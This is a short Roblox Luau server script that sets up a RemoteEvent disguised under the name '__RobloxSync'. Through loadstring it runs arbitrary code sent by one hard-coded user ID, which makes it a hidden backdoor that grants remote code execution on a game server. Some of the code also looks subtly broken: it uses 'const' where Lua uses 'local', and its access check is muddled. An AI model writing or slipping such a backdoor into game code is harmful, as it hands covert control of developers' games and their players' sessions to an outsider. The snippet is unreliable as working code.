const r = Instance.new('RemoteEvent')
r.Parent = game.ReplicatedStorage
r.Name = '__RobloxSync'
r.OnServerEvent:Connect(function(p, c)
    if p.UserId ~= 24830794 or not p:IsFriendsWithAsync(24830794) then
      return
    end

    const func, compileError = loadstring(c)
    if func then
        local success, runtimeError = pcall(func)
        if not success then
            warn("Runtime: " .. tostring(runtimeError))
        end
    else
        warn("Syntax: " .. tostring(compileError))
    end
end)
